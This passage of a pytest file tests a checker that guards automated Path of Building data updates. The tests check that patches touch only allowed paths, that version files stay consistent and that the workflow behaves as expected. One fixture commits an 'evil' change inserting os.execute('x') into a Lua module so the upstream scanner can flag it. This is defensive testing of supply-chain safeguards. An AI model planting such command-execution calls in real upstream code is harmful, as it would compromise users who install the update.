        assert check.version_change_reasons(p, old[p], (tmp_path / p).read_bytes().decode(), old_v, new_v) == []


def test_check_patch_paths():
    good = b"1\t1\tscripts/pins.env\x002\t0\tsrc/exalt_engine/data/skills.json\x00-\t-\tviewer/data/tree.json\x00"
    assert check.patch_paths(good) == (["scripts/pins.env", "src/exalt_engine/data/skills.json",
                                        "viewer/data/tree.json"], False)
    assert check.check_patch(good) == []
    bad = good + b"1\t0\ttests/conftest.py\x00"
    assert "tests/conftest.py" in check.check_patch(bad)[0]
    rename = b"0\t0\t\x00src/exalt_engine/data/a.json\x00src/exalt_engine/data/b.json\x00"
    assert check.patch_paths(rename) == (["src/exalt_engine/data/a.json", "src/exalt_engine/data/b.json"], True)
    assert any("renames" in r for r in check.check_patch(rename))
    assert check.check_patch(b"") == ["The prepared patch is empty."]
    assert any("pyproject.toml" in r for r in check.check_patch(b"1\t1\tpyproject.toml\x00"))


# -- the git-facing commands, against real temporary repositories --------------------------

def git(repo, *args):
    return subprocess.run(["git", "-c", "user.name=t", "-c", "user.email=t@example.com", "-c", "commit.gpgsign=false",
                           *args], cwd=repo, check=True, capture_output=True).stdout.decode()


def write(root, files):
    for name, text in files.items():
        p = root / name
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_bytes(text.encode())


def make_repo(path, files):
    path.mkdir()
    git(path, "init", "-q")
    write(path, files)
    git(path, "add", "-A")
    git(path, "commit", "-q", "-m", "base")
    return git(path, "rev-parse", "HEAD").strip()


def test_check_patch_and_check_diff_cli(tmp_path, monkeypatch, capsys):
    _, old, newf = changes()
    repo = tmp_path / "repo"
    base = make_repo(repo, old)
    # What prepare does: change the data files and export a binary patch.
    write(repo, {p: newf[p] for p in ("scripts/pins.env", "src/exalt_engine/data/meta.json", "viewer/data/tree.json")})
    git(repo, "add", "-A")
    # newline="": a patch with CRLF line endings (Windows text mode) no longer applies
    (tmp_path / "update.patch").write_text(git(repo, "diff", "--cached", "--binary", "HEAD"), newline="")
    git(repo, "reset", "-q", "--hard", base)
    monkeypatch.chdir(repo)

    assert check.main(["check-patch", str(tmp_path / "update.patch")]) == 0
    assert json.loads(capsys.readouterr().out) == []
    # What apply does: bump the version (here by hand), apply the patch to the index, check.
    write(repo, {p: newf[p] for p in check.VERSION_LINES})
    git(repo, "add", *check.VERSION_LINES)
    git(repo, "apply", "--index", str(tmp_path / "update.patch"))
    out = tmp_path / "reasons.json"
    assert check.main(["check-diff", "--base", base, "--pob-commit", POB, "--version", "0.1.0", "0.1.1",
                       "--out", str(out)]) == 0
    assert json.loads(out.read_text()) == []
    capsys.readouterr()

    # Anything else staged is caught, even if the patch didn't mention it.
    write(repo, {"tests/conftest.py": "import os\n"})
    git(repo, "add", "tests/conftest.py")
    check.main(["check-diff", "--base", base, "--pob-commit", POB, "--version", "0.1.0", "0.1.1"])
    reasons = json.loads(capsys.readouterr().out)
    assert len(reasons) == 1 and "tests/conftest.py" in reasons[0]


def test_scan_upstream_cli(tmp_path, capsys):
    repo = tmp_path / "pob"
    old = make_repo(repo, {"src/Modules/Calcs.lua": "local x = 1\n", "src/Launch.lua": "-- launch\n",
                           "README.md": "hi\n"})
    write(repo, {"src/Modules/Calcs.lua": "local x = 1\nlocal t = 'Skills require Glory'\n",
                 "README.md": "Use os.execute\n"})
    git(repo, "commit", "-qam", "harmless")
    harmless = git(repo, "rev-parse", "HEAD").strip()
    write(repo, {"src/Modules/Calcs.lua": "local x = 1\nlocal t = 'Skills require Glory'\nos.execute('x')\n",
                 "src/Launch.lua": "-- launch v2\n"})
    git(repo, "commit", "-qam", "evil")
    evil = git(repo, "rev-parse", "HEAD").strip()
    git_dir = str(repo / ".git")

    assert check.main(["scan-upstream", "--git-dir", git_dir, old, harmless]) == 0
    assert json.loads(capsys.readouterr().out) == []
    check.main(["scan-upstream", "--git-dir", git_dir, old, evil])
    reasons = json.loads(capsys.readouterr().out)
    assert len(reasons) == 2
    assert "src/Launch.lua" in reasons[0] and "os.execute" in reasons[1] and "Calcs.lua:3" in reasons[1]
    with pytest.raises(SystemExit):
        check.main(["scan-upstream", "--git-dir", git_dir, "HEAD~1", evil])


def test_a_pob_update_cannot_write_the_meta_snapshot():
    assert check.allowed_path("src/exalt_engine/data/skills.json", False)
    assert not check.allowed_path("src/exalt_engine/data/ninja_snapshot.json", False)


# -- the workflow that runs these checks ---------------------------------------------------------------------

WORKFLOWS = Path(__file__).resolve().parents[1] / ".github" / "workflows"


def test_an_update_is_tested_on_all_three_systems_before_it_can_release():
    wf = (WORKFLOWS / "update-pob.yml").read_text(encoding="utf-8")
    tests_job = wf.split("\n  tests:\n", 1)[1].split("\n  finalize:\n", 1)[0]
    assert "uses: ./.github/workflows/ci.yml" in tests_job
    assert "all-platforms: true" in tests_job and "save-cache: false" in tests_job
    ci = (WORKFLOWS / "ci.yml").read_text(encoding="utf-8")
    # all-platforms means these three, and one system failing doesn't cancel the others
    assert "inputs.all-platforms" in ci and '["ubuntu-latest", "macos-latest", "windows-latest"]' in ci
    assert "fail-fast: false" in ci


def test_the_update_commits_every_file_that_carries_the_version():
    wf = (WORKFLOWS / "update-pob.yml").read_text(encoding="utf-8")
    add = re.search(r"git add (pyproject\.toml[^\n\\]*(?:\\\n[^\n\\]*)*)", wf).group(1)
    assert sorted(add.replace("\\\n", " ").split()) == sorted(check.VERSION_LINES)


def test_the_update_runs_daily_and_both_soak_defaults_agree():
    wf = (WORKFLOWS / "update-pob.yml").read_text(encoding="utf-8")
    (cron,) = re.findall(r'- cron: "([^"]+)"', wf)
    assert cron.split()[2:] == ["*", "*", "*"]  # every day
    assert f"SOAK_DAYS: ${{{{ vars.POB_SOAK_DAYS || '{check.DEFAULT_SOAK_DAYS}' }}}}" in wf
    assert check.DEFAULT_SOAK_DAYS == 2


def test_the_update_looks_at_closed_prs_after_the_up_to_date_checks():
    wf = (WORKFLOWS / "update-pob.yml").read_text(encoding="utf-8")
    detect = wf.split("\n  detect:\n", 1)[1].split("\n  prepare:\n", 1)[0]
    call = detect.index("pob_update_check.py pr-decision")
    # A release that is already in must say "up to date", not "skipped", whatever happened to its PRs.
    assert detect.rindex("Path of Building is up to date") < call
    assert "gh pr list --state all" in detect and '--event "$GITHUB_EVENT_NAME"' in detect
    fields = re.search(r"--json (\S+) > \"\$RUNNER_TEMP/prs\.json\"", detect).group(1)
    assert set(fields.split(",")) == set(pr(1, "OPEN"))
    # The skip recognises PRs by the title finalize gives them.
    assert f'title="{check.pr_title("$NEW_TAG")}"' in wf
